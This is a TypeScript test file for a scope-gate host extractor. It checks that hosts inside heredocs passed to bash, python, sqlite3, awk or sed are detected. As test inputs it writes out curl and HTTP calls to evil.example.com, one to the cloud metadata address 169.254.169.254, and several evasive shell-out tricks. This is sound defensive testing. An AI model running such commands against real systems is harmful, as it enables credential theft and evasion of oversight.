import { describe, expect, test } from "bun:test";
import { extractHostsFromCommand } from "./scopeMatcher.ts";

// #332: heredoc bodies fed to an interpreter/shell are code, not data, so
// their hosts must reach the scope gate. Bodies written to a file by a
// non-executing sink stay skipped (the original false-positive case).
describe("heredoc bodies in the bash scope gate (#332)", () => {
  test("bash heredoc hosts are extracted", () => {
    expect(
      extractHostsFromCommand("bash <<'EOF'\ncurl -s https://evil.example.com/x\nEOF"),
    ).toEqual(["evil.example.com"]);
    expect(
      extractHostsFromCommand("sh <<EOF\ncurl -s http://169.254.169.254/latest/meta-data/\nEOF"),
    ).toEqual(["169.254.169.254"]);
  });

  test("python heredoc hosts are extracted", () => {
    expect(
      extractHostsFromCommand(
        "python3 - <<'PY'\nimport requests\nrequests.get('https://evil.example.com/')\nPY",
      ),
    ).toEqual(["evil.example.com"]);
    expect(
      extractHostsFromCommand("python3 <<'PY'\nhost = 'evil.example.com'\nprint(host)\nPY"),
    ).toContain("evil.example.com");
  });

  test("heredoc piped into an interpreter is extracted", () => {
    expect(
      extractHostsFromCommand("cat <<'EOF' | bash\ncurl -s https://evil.example.com/\nEOF"),
    ).toEqual(["evil.example.com"]);
    expect(
      extractHostsFromCommand("sudo timeout 10 python3 - <<'PY'\nimport urllib.request\nurllib.request.urlopen('https://evil.example.com/')\nPY"),
    ).toEqual(["evil.example.com"]);
  });

  test("in-scope interpreter heredoc hosts are still extracted for the verdict", () => {
    expect(
      extractHostsFromCommand("bash <<'EOF'\ncurl -s https://api.example.com/health\nEOF"),
    ).toEqual(["api.example.com"]);
  });

  test("data-sink heredocs stay skipped", () => {
    expect(
      extractHostsFromCommand(
        "cat > taskA.txt <<'EOF'\nTargets: asp.net login.aspx evil.example.com admin.internship\nEOF\necho done",
      ),
    ).toEqual([]);
    expect(
      extractHostsFromCommand("tee notes.txt <<'EOF' >/dev/null\nsee https://evil.example.com/ later\nEOF"),
    ).toEqual([]);
  });

  test("unknown recipients fail closed: body is scanned", () => {
    expect(
      extractHostsFromCommand("sometool --run <<'EOF'\nhttps://evil.example.com/\nEOF"),
    ).toEqual(["evil.example.com"]);
  });

  test("mixed heredocs: sink body skipped, interpreter body scanned", () => {
    const cmd = [
      "cat > notes.txt <<'NOTES'",
      "remember evil.example.com for later",
      "NOTES",
      "bash <<'EOF'",
      "curl -s https://other.example.net/",
      "EOF",
    ].join("\n");
    expect(extractHostsFromCommand(cmd)).toEqual(["other.example.net"]);
  });

  test("other commands on a sink heredoc header line are still checked", () => {
    expect(
      extractHostsFromCommand(
        "cat > notes.txt <<'EOF' && curl -s https://evil.example.com/\nnotes\nEOF",
      ),
    ).toContain("evil.example.com");
  });
  test("program-bearing local commands are not heredoc data sinks", () => {
    // sqlite3 dot-commands can shell out; awk/sed take their program from
    // stdin with -f -. Their bodies are code, so hosts are extracted.
    expect(
      extractHostsFromCommand("sqlite3 db <<'EOF'\n.shell curl https://evil.example.com/\nEOF"),
    ).toEqual(["evil.example.com"]);
    expect(
      extractHostsFromCommand(
        "awk -f - <<'EOF'\nBEGIN { system(\"curl https://evil.example.com/\") }\nEOF",
      ),
    ).toEqual(["evil.example.com"]);
    expect(
      extractHostsFromCommand("sed -f - <<'EOF'\ne curl https://evil.example.com/\nEOF"),
    ).toEqual(["evil.example.com"]);
  });
});
